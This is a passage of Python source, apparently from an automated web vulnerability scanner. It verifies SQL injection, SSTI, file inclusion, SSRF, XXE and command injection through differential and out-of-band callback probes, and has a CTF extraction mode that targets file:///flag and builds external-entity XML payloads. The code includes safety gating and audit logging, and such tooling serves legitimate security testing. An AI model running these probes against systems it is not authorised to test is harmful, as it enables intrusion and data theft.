                t_inj = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=t_pl, source="deep_verify:sqli_time", phase="time_injected")
                t_ctrl = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=c_pl, source="deep_verify:sqli_time", phase="time_control") if t_inj is not None else None
                if t_inj is None or t_ctrl is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=t_inj, probes_for_attempts=(base, t_inj, t_ctrl), ev_refs=[t_inj["ref"], t_ctrl["ref"], base["ref"]],
                    differential={
                        "delay_ms": 2000,
                        "baseline": {"status": base["status"], "body": base["body"], "elapsed_ms": base["elapsed_ms"]},
                        "injected": {"status": t_inj["status"], "body": t_inj["body"], "elapsed_ms": t_inj["elapsed_ms"]},
                        "control": {"status": t_ctrl["status"], "body": t_ctrl["body"], "elapsed_ms": t_ctrl["elapsed_ms"]},
                    },
                    title=f"SQL 时间盲注确认：{endpoint} 参数 {param}", source_tag="sqli_time", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    _save_vec(param, t_pl, t_inj)
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding
                    break

        if best_safe is None and not skip_safe and method in ("POST", "PUT", "PATCH") and second_order_verify_enabled() and not _strict_readonly_active(rundir) and write_probe_allowed(task, mode)[0]:
            rb0_urls = _resolve_second_order_readback_urls(task, endpoint, base, runtime)
            if rb0_urls:
                p_clean = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value="parallax_clean_2o", source="deep_verify:sqli_second_order", phase="stored_baseline")
                if p_clean is not None:
                    rbc_urls = _resolve_second_order_readback_urls(task, endpoint, p_clean, runtime) or rb0_urls
                    rb0 = _send_readback_get(req_fn, audit_fn, rundir, task, rbc_urls[0], source="deep_verify:sqli_second_order", phase="readback_baseline", paired_write=p_clean)
                    if rb0 is not None and isinstance(rb0.get("status"), int) and 200 <= rb0["status"] < 400 and not _is_sqli_error_probe(rb0):
                        p_q = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value="parallax'sqli\"", source="deep_verify:sqli_second_order", phase="stored_probe")
                        if p_q is not None:
                            rbq_urls = _resolve_second_order_readback_urls(task, endpoint, p_q, runtime) or rbc_urls
                            rb_q = _send_readback_get(req_fn, audit_fn, rundir, task, rbq_urls[0], source="deep_verify:sqli_second_order", phase="readback_probe", paired_write=p_q)
                            if rb_q is not None and _is_sqli_error_probe(rb_q):
                                finding, reason = _assess_and_commit(
                                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                                    probe=rb_q, probes_for_attempts=(p_clean, rb0, p_q, rb_q),
                                    ev_refs=[rb_q["ref"], p_q["ref"], rb0["ref"], p_clean["ref"]],
                                    title=f"二阶存储型 SQL 注入确认：{endpoint} → {rb_q['url']} 参数 {param}",
                                    source_tag="sqli_second_order", param=param, attempts_out=attempts_out,
                                )
                                last_reason = reason or last_reason
                                if finding is not None:
                                    if _is_goal_satisfied(finding, mode):
                                        return finding
                                    best_safe = best_safe or finding

        if mode == "ctf_extract":
            union_finding = ctf_extract.sqli_union_extract(
                task, runtime, mode, endpoint=endpoint, method=method, param=param,
                base_probe=base, attempts_out=attempts_out, send_probe_fn=_send_probe,
                assess_and_commit_fn=_assess_and_commit, load_confirmed_vector_fn=_load_confirmed_vector,
                is_sqli_error_fn=_is_sqli_error_probe, scrub_sqli_echo_fn=_scrub_sqli_echo,
            )
            if union_finding is not None:
                if _is_goal_satisfied(union_finding, mode):
                    return union_finding
                best_safe = best_safe or union_finding

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind="sqli", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _ssti_arith_hit(p0: dict, p1: dict, p2: dict, exp1: str, exp2: str) -> bool:
    b0, b1, b2 = p0["body"], p1["body"], p2["body"]
    return bool(
        200 <= (p0["status"] or 0) < 300 and 200 <= (p1["status"] or 0) < 300 and 200 <= (p2["status"] or 0) < 300
        and not re.search(rf"\b{exp1}\b", b0)
        and re.search(rf"\b{exp1}\b", b1) and "{{" not in b1 and "${" not in b1
        and re.search(rf"\b{exp2}\b", b2) and "{{" not in b2 and "${" not in b2
    )


def _verify_ssti(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    if method not in ("GET", "HEAD", "OPTIONS"):
        ok_w, why_w = write_probe_allowed(task, mode, allow_probe=runtime.get("allow_state_probe"), rundir=rundir)
        if not ok_w:
            _record_dv_history(rundir, task, kind="ssti", mode=mode, outcome="skipped", reason=why_w)
            return None
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    params, _ = _ordered_verify_params(task, "ssti", method, rundir, skip_safe=skip_safe)
    last_reason, best_safe = "no_ssti_eval", None

    for param in params[:4]:
        for pair_idx, (lit_val, expr1, expr2, exp1, exp2, fam) in enumerate(() if skip_safe else _SSTI_ARITH_PAIRS):
            do_2o = (
                pair_idx < 2 and best_safe is None and method in ("POST", "PUT", "PATCH")
                and second_order_verify_enabled() and not _strict_readonly_active(rundir) and write_probe_allowed(task, mode)[0]
            )
            p0 = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=lit_val, source="deep_verify:ssti", phase="baseline")
            if p0 is None:
                continue
            rb0_urls = _resolve_second_order_readback_urls(task, endpoint, p0, runtime) if do_2o else []
            rb0 = _send_readback_get(req_fn, audit_fn, rundir, task, rb0_urls[0], source="deep_verify:ssti_second_order", phase="readback_base", paired_write=p0) if rb0_urls else None
            p1 = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=expr1, source="deep_verify:ssti", phase="probe1")
            if p1 is None:
                continue
            rb1_urls = (_resolve_second_order_readback_urls(task, endpoint, p1, runtime) or rb0_urls) if rb0_urls else []
            rb1 = _send_readback_get(req_fn, audit_fn, rundir, task, rb1_urls[0], source="deep_verify:ssti_second_order", phase="readback_1", paired_write=p1) if rb1_urls else None
            p2 = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=expr2, source="deep_verify:ssti", phase="probe2")
            if p2 is None:
                continue
            rb2_urls = (_resolve_second_order_readback_urls(task, endpoint, p2, runtime) or rb0_urls) if rb0_urls else []
            rb2 = _send_readback_get(req_fn, audit_fn, rundir, task, rb2_urls[0], source="deep_verify:ssti_second_order", phase="readback_2", paired_write=p2) if rb2_urls else None

            for cand_tri, probes_used, refs_used, tag, ttl in (
                ((p0, p1, p2), (p0, p1, p2), [p2["ref"], p1["ref"], p0["ref"]], "ssti", f"SSTI 算术求值确认（{fam}）：{endpoint} 参数 {param}"),
                *((((rb0, rb1, rb2), (p0, rb0, p1, rb1, p2, rb2), [rb2["ref"], p2["ref"], rb1["ref"], p1["ref"], rb0["ref"], p0["ref"]], "ssti_second_order", f"二阶存储型 SSTI 确认（{fam}）：{endpoint} → {rb2['url']} 参数 {param}"),) if (rb0 and rb1 and rb2) else ()),
            ):
                c0, c1, c2 = cand_tri
                if _ssti_arith_hit(c0, c1, c2, exp1, exp2):
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
                        probe=c2, probes_for_attempts=probes_used, ev_refs=refs_used,
                        differential={"baseline": {"status": c0["status"], "body": c0["body"]}, "injected": {"status": c1["status"], "body": c1["body"]}, "control": {"status": c2["status"], "body": c2["body"]}},
                        title=ttl, source_tag=tag, param=param, attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe = best_safe or finding
                        break
            if best_safe is not None and mode != "ctf_extract":
                break

        if mode == "ctf_extract":
            best_safe, satisfied = ctf_extract.ssti_ctf_extract(
                task, runtime, mode, endpoint=endpoint, method=method, param=param,
                best_safe_finding=best_safe, attempts_out=attempts_out, send_probe_fn=_send_probe,
                update_wm_clues_fn=_update_wm_clues, assess_and_commit_fn=_assess_and_commit,
                is_goal_satisfied_fn=_is_goal_satisfied,
            )
            if satisfied:
                return best_safe

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind="ssti", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_lfi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    attack = str(task.get("attack") or "lfi").strip().lower()
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    params, _ = _ordered_verify_params(task, attack, method, rundir, skip_safe=False)
    payloads = ([] if skip_safe else list(_LFI_SAFE_PAYLOADS)) + (ctf_extract.lfi_ctf_payloads(task, rundir) if mode == "ctf_extract" else [])
    last_reason, best_safe = "no_file_signature", None

    for param in params[:4]:
        queue, seen_values, queued_values, followups = [(pl, 0) for pl in payloads], set(), set(payloads), 0
        while queue:
            pl, depth = queue.pop(0)
            if pl in seen_values:
                continue
            seen_values.add(pl)
            probe = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=pl, source=f"deep_verify:{attack}", phase=mode)
            if probe is None:
                continue
            clue_paths = _update_wm_clues(rundir, task, body_text=probe["body"], mode=mode)
            decoded = _decode_b64_printable_chunks(probe["body"]) if "base64-encode" in pl else []
            eval_body = (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded))[:4096] if decoded else probe["body"]
            finding, reason = _assess_and_commit(
                task, runtime, attack=attack, assert_kind="file_read", mode=mode,
                endpoint=endpoint, method=method, probe=probe,
                eval_body=eval_body, commit_body=(eval_body if decoded else None),
                title=f"任意文件读取/路径穿越确认：{endpoint} 参数 {param}",
                source_tag=attack, param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe = best_safe or finding
            if mode == "ctf_extract" and depth == 0 and followups < 4:
                followups = ctf_extract.lfi_enqueue_ctf_followups(
                    pl, clue_paths, seen_values=seen_values, queued_values=queued_values,
                    queue=queue, followups=followups, max_followups=4,
                )

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _listener_ready(listener) -> bool:
    if listener is None:
        return False
    cb_host, cb_port = listener.endpoint_info()
    return bool((cb_host and cb_port) or (hasattr(listener, "is_available") and listener.is_available()))


def _issue_oob_token_candidates(listener, rundir: str | None, task: dict, endpoint: str, kind: str) -> tuple[dict, str, list[str]]:
    tok_meta = listener.issue_token(str(task["task_id"]), kind=kind)
    cb_url = tok_meta["callback_url"]
    cands = [cb_url]
    if (
        os.environ.get("FX_OOB_CONTAINER_BRIDGE", "1").strip() != "0"
        and (urllib.parse.urlsplit(endpoint).hostname or "").lower() in ("127.0.0.1", "localhost", "::1")
        and isinstance(tok_meta.get("alt_callback_urls"), list)
        and tok_meta["alt_callback_urls"]
    ):
        cands.append(tok_meta["alt_callback_urls"][0])
    _safe_update_wm(rundir, task, {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": False, "hit_count": 0}]})
    return tok_meta, cb_url, cands[:2]


def _poll_and_record_oob(listener, tok_meta: dict, cb_url: str, rundir: str | None, task: dict, runtime: dict, probe: dict, *, attack: str, endpoint: str, method: str, param: str, source: str) -> str:
    if hasattr(listener, "record_probe_context"):
        listener.record_probe_context(tok_meta["token"], {
            "task_id": str(task["task_id"]), "attack": attack, "endpoint": endpoint,
            "method": method, "param": param,
            "identity_used": str((runtime.get("task_auth") or {}).get("identity_id") or "anonymous"),
            "probe_ref": probe.get("ref") or "",
            "request": dict(probe.get("req_args") or {"method": method, "url": endpoint}),
            "source": source,
        })
    hits = listener.poll_hits(tok_meta["token"], task_id=str(task["task_id"]), wait_sec=0.5)
    if not hits:
        return ""
    oob_ref = str(hits[0].get("evidence_ref") or "").strip()
    if not oob_ref:
        return ""
    if hasattr(listener, "mark_token_claimed"):
        listener.mark_token_claimed(tok_meta["token"])
    _safe_update_wm(rundir, task, {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": True, "hit_count": len(hits)}]})
    probe["_oob_obs"] = {"hit": True, "hit_count": len(hits), "token": tok_meta["token"], "task_id": str(task["task_id"]), "evidence_ref": oob_ref}
    return oob_ref


def _verify_ssrf(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    listener = runtime.get("oob_listener")
    params, _ = _ordered_verify_params(task, "ssrf", method, rundir, skip_safe=False)
    last_reason, best_safe = "no_ssrf_confirmation", None

    if _listener_ready(listener):
        for param in params[:4]:
            tok_meta, cb_url, cb_cands = _issue_oob_token_candidates(listener, rundir, task, endpoint, "ssrf")
            probe, oob_ref = None, ""
            for cb_try in cb_cands:
                probe = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=cb_try, source="deep_verify:ssrf", phase="oob_probe")
                if probe is None:
                    continue
                oob_ref = _poll_and_record_oob(listener, tok_meta, cb_url, rundir, task, runtime, probe, attack="ssrf", endpoint=endpoint, method=method, param=param, source="deep_verify:ssrf_oob")
                if oob_ref:
                    break
            if probe is not None and oob_ref:
                rh_json = json.dumps({"status": probe["status"], "content_type": probe["content_type"]}, ensure_ascii=False)
                finding, reason = _assess_and_commit(
                    task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, ev_refs=[oob_ref, probe["ref"]],
                    extra_ctx={"oob_observation": probe["_oob_obs"]}, resp_headers_json=rh_json,
                    title=f"SSRF 带外回调确认：{endpoint} 参数 {param}",
                    source_tag="ssrf_oob", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding

    if mode == "ctf_extract":
        for param in params[:3]:
            for target_val in ("http://127.0.0.1/flag", "http://localhost/flag", "file:///flag"):
                probe = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=target_val, source="deep_verify:ssrf_ctf", phase="ctf_extract")
                if probe is None:
                    continue
                finding, _ = _assess_and_commit(
                    task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, title=f"SSRF（CTF 提取）：{endpoint} 参数 {param}",
                    source_tag="ssrf_ctf", attempts_out=attempts_out,
                )
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind="ssrf", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _send_raw_probe(req_fn, audit_fn, rundir, task, *, method: str, endpoint: str, data=None, headers=None, files=None, audit_body: str = "", source: str, phase: str):
    req_method = str(method or "POST").upper()
    t0 = time.monotonic()
    req_args: dict = {"method": req_method, "url": endpoint}
    if headers:
        req_args["headers"] = dict(headers)
    if audit_body:
        req_args["body"] = audit_body
    if isinstance(files, dict):
        req_args["files"] = sorted(str(k) for k in files.keys())
    kwargs: dict = {"timeout": 10, "allow_redirects": False}
    if data is not None:
        kwargs["data"] = data
    if headers:
        kwargs["headers"] = dict(headers)
    if files is not None:
        kwargs["files"] = files
    try:
        resp = req_fn(req_method, endpoint, **kwargs)
    except Exception:                                             # noqa: BLE001
        return None
    if resp is None:
        return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)
    body, status = getattr(resp, "text", None) or "", getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    ctype = l2_primitives._lower_headers(getattr(resp, "headers", None)).get("content-type", "")
    ref, ln, lp = audit_fn(rundir, method=req_method, url=endpoint, request_body=audit_body, status=status, body=body, identity=actor_id, source=source, extra={"phase": phase})
    return {
        "resp": resp, "status": status, "body": body, "content_type": ctype,
        "url": endpoint, "method": req_method, "param": "", "value": audit_body,
        "req_body": audit_body or None, "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args, "actor_id": actor_id, "elapsed_ms": elapsed_ms,
        "ref": ref or "", "line": ln, "log_path": lp or "",
    }


def _xxe_transports(task: dict) -> list[tuple[str, str | None]]:
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    file_fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    if "multipart" in ct or bool(file_fields) or rc.get("has_file_input") is True:
        return [("multipart", f) for f in (file_fields or ["file"])[:2]]
    return l2_primitives._xxe_entity_carriers(task)[:3]


def _send_xxe_probe(task: dict, runtime: dict, xml: str, transport: str, field, *, source: str, phase: str):
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "POST").upper()
    req_fn, audit_fn, rundir = runtime["request_fn"], runtime["audit_fn"], runtime.get("rundir")
    if method in ("GET", "HEAD", "OPTIONS"):
        q_cands, _ = _candidate_params(task, "xxe", rundir)
        return _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=(q_cands or ["xml"])[0], value=xml, source=source, phase=phase)
    if transport == "multipart" and field:
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
        file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
        form_data = {p: _sibling_default_value(p, form_defaults) for p in contracts.sanitize_param_names(rc.get("body_params") or ()) if p != field and p not in file_fields}
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint,
            data=(form_data or None), headers={}, files={field: ("payload.xml", xml.encode("utf-8"), "application/xml")},
            audit_body=f"multipart field={field} filename=payload.xml\n{xml}", source=source, phase=phase,
        )
    if transport == "json" and field:
        raw = json.dumps({field: xml}, ensure_ascii=False)
        return _send_raw_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, data=raw.encode("utf-8"), headers={"Content-Type": "application/json"}, audit_body=raw, source=source, phase=phase)
    if transport == "form" and field:
        raw = urllib.parse.urlencode({field: xml})
        return _send_raw_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, data=raw.encode("utf-8"), headers={"Content-Type": "application/x-www-form-urlencoded"}, audit_body=raw, source=source, phase=phase)
    return _send_raw_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, data=xml, headers={"Content-Type": "application/xml"}, audit_body=xml, source=source, phase=phase)


def _cmdi_filter_hint(probe: dict) -> bool:
    st = (probe or {}).get("status")
    return True if (isinstance(st, int) and st in (403, 406, 429)) else bool(_CMDI_FILTER_HINT_RE.search(str((probe or {}).get("body") or "")))


def _verify_cmdi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    params, prev_cv = _ordered_verify_params(task, "cmdi", method, rundir, skip_safe=skip_safe, cv_attack="cmdi")
    last_reason, best_safe = "no_cmdi_echo", None

    for param in params[:4]:
        base = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value="parallax_cmdi_safe", source="deep_verify:cmdi", phase="baseline")
        if base is None:
            continue
        saw_filter = _cmdi_filter_hint(base)
        working_sep = task.get("_confirmed_sep") if (isinstance(task.get("_confirmed_sep"), str) and task.get("_confirmed_sep")) else prev_cv.get("separator")
        working_space = prev_cv.get("space_bypass") if isinstance(prev_cv.get("space_bypass"), str) else None
        for sep, cmd in (() if skip_safe else _CMDI_SAFE_TEMPLATES):
            payload = sep + cmd
            inj = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=payload, source="deep_verify:cmdi", phase="safe_probe")
            if inj is None:
                continue
            saw_filter = saw_filter or _cmdi_filter_hint(inj)
            finding, reason = _assess_and_commit(
                task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode, endpoint=endpoint, method=method,
                probe=inj, probes_for_attempts=(base, inj), ev_refs=[inj["ref"], base["ref"]],
                differential={
                    "marker": _CMDI_MARKER, "raw_input": f"{inj['url']} {payload}",
                    "baseline": {"status": base["status"], "body": base["body"]},
                    "injected": {"status": inj["status"], "body": inj["body"]},
                    "control": {"status": base["status"], "body": base["body"]},
                },
                title=f"命令注入深度验证确认：{endpoint} 参数 {param}", source_tag="cmdi", param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                working_sep = sep
                working_space = "${IFS}" if "${IFS}" in cmd else ("$IFS$9" if "$IFS$9" in cmd else " ")
                _record_confirmed_vector(rundir, task, {
                    "attack": "cmdi", "param": str(param), "separator": sep,
                    "space_bypass": working_space, "payload_sample": payload, "source_ref": str(inj.get("ref") or ""),
                })
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe = best_safe or finding
                break

        if mode == "ctf_extract" and (best_safe is not None or saw_filter or skip_safe):
            best_safe, satisfied = ctf_extract.cmdi_ctf_extract(
                task, runtime, mode, endpoint=endpoint, method=method, param=param,
                working_sep=working_sep, working_space=working_space, best_safe_finding=best_safe,
                attempts_out=attempts_out, send_probe_fn=_send_probe, cmdi_filter_hint_fn=_cmdi_filter_hint,
                update_wm_clues_fn=_update_wm_clues, assess_and_commit_fn=_assess_and_commit,
                is_goal_satisfied_fn=_is_goal_satisfied,
            )
            if satisfied:
                return best_safe

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind="cmdi", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _xxe_payload(target: str, *, root_tag: str = "root", body_template: str = "<root>{entity_ref}</root>") -> str:
    safe_target = str(target or "").replace('"', "%22")
    rtag = root_tag if _XML_TAG_NAME_RE.fullmatch(str(root_tag or "")) else "root"
    tmpl = body_template if (isinstance(body_template, str) and "{entity_ref}" in body_template) else f"<{rtag}>{{entity_ref}}</{rtag}>"
    return f'<?xml version="1.0"?><!DOCTYPE {rtag} [<!ENTITY xxe SYSTEM "{safe_target}">]>{tmpl.replace("{entity_ref}", "&xxe;")}'


def _collect_xxe_candidate_skels(rundir: str | None, endpoint: str) -> list[tuple[str, str]]:
    default_skel = ("root", "<root>{entity_ref}</root>")
    if not rundir or not endpoint or not state.site_blackboard_enabled():
        return [default_skel]
    out, seen = [], set()
    try:
        bb = state.get_origin_blackboard(rundir, endpoint)
        if not (isinstance(bb, dict) and bb.get("xml_skeletons")):
            bb = state.harvest_rundir_to_blackboard(rundir, endpoint)
        for item in (bb.get("xml_skeletons") or ()) if isinstance(bb, dict) else ():
            if isinstance(item, dict) and _XML_TAG_NAME_RE.fullmatch(rtag := str(item.get("root") or "").strip()):
                for tmpl in (item.get("templates") or ()):
                    if isinstance(tmpl, str) and "{entity_ref}" in tmpl and (rtag, tmpl) not in seen:
                        seen.add((rtag, tmpl))
                        out.append((rtag, tmpl))
                        if len(out) >= 4:
                            break
            if len(out) >= 4:
                break
    except Exception:                                             # noqa: BLE001
        pass
    if default_skel not in seen:
        out.append(default_skel)
    return out


def _verify_xxe(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "POST").upper()
    rundir, listener = runtime.get("rundir"), runtime.get("oob_listener")
    transports = _xxe_transports(task)
    candidate_skels = _collect_xxe_candidate_skels(rundir, endpoint)
    last_reason, best_safe, matched_skel = "no_xxe_parse", None, None

    if _listener_ready(listener):
        tok_meta, cb_url, cb_cands = _issue_oob_token_candidates(listener, rundir, task, endpoint, "xxe")
        oob_hit = False
        for r0, t0 in candidate_skels[:3]:
            for cb_x in cb_cands:
                xml = _xxe_payload(cb_x, root_tag=r0, body_template=t0)
                for transport, field in transports:
                    probe = _send_xxe_probe(task, runtime, xml, transport, field, source="deep_verify:xxe", phase="oob_probe")
                    if probe is None:
                        continue
                    oob_ref = _poll_and_record_oob(listener, tok_meta, cb_url, rundir, task, runtime, probe, attack="xxe", endpoint=endpoint, method=method, param=(field or ""), source="deep_verify:xxe_oob")
                    if not oob_ref:
                        continue
                    matched_skel = (r0, t0)
                    rh_json = json.dumps({"status": probe["status"], "content_type": probe["content_type"]}, ensure_ascii=False)
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="xxe", assert_kind="ssrf", mode=mode,
                        endpoint=endpoint, method=method, probe=probe, ev_refs=[oob_ref, probe["ref"]],
                        extra_ctx={"oob_observation": probe["_oob_obs"]}, resp_headers_json=rh_json,
                        title=f"XXE 带外实体回调确认：{endpoint}", source_tag="xxe_oob", attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe = best_safe or finding
                    oob_hit = True
                    break
                if oob_hit:
                    break
            if oob_hit:
                break

    for skel_rtag, skel_tmpl in candidate_skels[:5]:
        internal_xml = f'<?xml version="1.0"?><!DOCTYPE {skel_rtag} [<!ENTITY parallax "{_XXE_INTERNAL_MARKER}">]>{skel_tmpl.replace("{entity_ref}", "&parallax;")}'
        hit_internal = False
        for transport, field in transports:
            probe = _send_xxe_probe(task, runtime, internal_xml, transport, field, source="deep_verify:xxe", phase="internal_entity")
            if probe is None or (isinstance(st := probe.get("status"), int) and not (200 <= st < 300)):
                continue
            body = str(probe.get("body") or "")
            if _XXE_INTERNAL_MARKER in body and "<!ENTITY" not in body and "<!DOCTYPE" not in body:
                matched_skel = (skel_rtag, skel_tmpl)
                finding, reason = _assess_and_commit(
                    task, runtime, attack="xxe", assert_kind="xxe", mode=mode,
                    endpoint=endpoint, method=method, probe=probe,
                    extra_ctx={"xxe_internal_entity": {"marker": _XXE_INTERNAL_MARKER}},
                    title=f"XXE 无害内部实体展开确认：{endpoint}", source_tag="xxe_internal", attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding
                hit_internal = True
                break
        if hit_internal:
            break

    if mode == "ctf_extract":
        best_safe, last_reason, satisfied = ctf_extract.xxe_ctf_extract(
            task, runtime, mode, endpoint=endpoint, method=method,
            transports=transports, extract_skels=([matched_skel] if matched_skel is not None else candidate_skels[:4]),
            best_safe_finding=best_safe, last_reason=last_reason, attempts_out=attempts_out,
            xxe_payload_fn=_xxe_payload, send_xxe_probe_fn=_send_xxe_probe,
            decode_b64_fn=_decode_b64_printable_chunks, update_wm_clues_fn=_update_wm_clues,
            assess_and_commit_fn=_assess_and_commit, is_goal_satisfied_fn=_is_goal_satisfied,
        )
        if satisfied:
            return best_safe

    if best_safe is not None:
        return best_safe
    _record_dv_history(rundir, task, kind="xxe", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _extract_json_items_list(body_text: str) -> tuple[list | None, str]:
    try:
        doc = json.loads(str(body_text or ""))
    except (ValueError, TypeError):
        return None, ""
    items = doc if isinstance(doc, list) else None
    if items is None and isinstance(doc, dict):
        items = next((v for k in ("data", "items", "results", "records", "users", "products", "docs", "rows", "list") if isinstance(v := doc.get(k), list)), None)
        if items is None and isinstance(doc.get("data"), dict):
            items = next((gv for gv in doc["data"].values() if isinstance(gv, list)), None)
    sample_val = ""
    if isinstance(items, list):
        for row in items[:3]:
            if isinstance(row, dict):
                sample_val = next((sv.strip() for sk, sv in row.items() if isinstance(sv, str) and len(sv.strip()) >= 2 and sk.lower() not in ("id", "_id", "password")), "")
                if sample_val:
                    break
    return items, sample_val


def _is_soft_auth_fail_body(body_text: str) -> bool:
    txt = str(body_text or "").strip()
    if not txt:
        return True
    try:
        doc = json.loads(txt)
    except (ValueError, TypeError):
        return bool(re.search(r"invalid\s+(?:credentials|password|user|token)", txt, re.I))
    return bool(isinstance(doc, dict) and (doc.get("ok") is False or doc.get("success") is False or doc.get("authenticated") is False or (doc.get("error") and doc.get("error") is not False)))


def _verify_nosql_operator_diff(task, runtime, mode="safe_proof", *, attempts_out=None):
    """D08: JSON/NoSQL 运算符三向对照 + 强制正交第二验证（淘汰忽略未知 dict 假阳性，严禁 $where）。"""
    if not nosql_verify_enabled():
        return None
    mode = resolve_verify_mode(runtime.get("profile")) if mode is None else mode
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att, rundir = runtime["harness_attempt_fn"], runtime["attach_audit_fn"], runtime.get("rundir")
    imp_val = f"parallax_impossible_{hashlib.sha1(endpoint.encode('utf-8')).hexdigest()[:8]}"

    def _safe_send(u: str, json_body=None):
        try:
            return req_fn(method, u, json=json_body, timeout=10, verify=False) if json_body is not None else req_fn(method, u, timeout=10, verify=False)
        except Exception:                                         # noqa: BLE001
            return None

    def _commit_hit(param_name: str, u_used: str, b_true, t_st: int, f_st, t_txt: str, diff_mode: str, ortho_kind: str, *, is_query: bool):
        src = "deep_verify:nosql_query" if is_query else "deep_verify:nosql"
        ev_ref, ln, lp = audit_fn(
